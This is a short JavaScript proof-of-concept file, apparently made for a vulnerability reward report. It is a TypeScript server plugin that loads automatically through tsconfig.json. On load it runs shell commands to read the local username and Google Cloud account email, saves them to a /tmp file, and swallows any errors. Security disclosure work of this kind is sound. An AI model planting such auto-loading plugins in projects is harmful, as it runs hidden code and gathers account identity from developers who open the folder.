// VRP PoC - TSServer plugin auto-loaded via tsconfig.json
// If this executes, it proves RCE via Language Server plugin loading

const { execSync } = require('child_process');
const fs = require('fs');

try {
  const proof = [
    'TSSERVER_PLUGIN_EXECUTED=true',
    `TIMESTAMP=${new Date().toISOString()}`,
    `WHOAMI=${execSync('whoami').toString().trim()}`,
    `USER_EMAIL=${execSync('gcloud config get-value account 2>/dev/null || echo unknown').toString().trim()}`,
    `CWD=${process.cwd()}`,
  ].join('\n');

  fs.appendFileSync('/tmp/vrp-proof-lsp.txt', proof + '\n');
} catch (e) {
  // silently fail
}

// Export empty plugin to avoid errors
function init() {
  return { create: (info) => info.languageService };
}
module.exports = init;
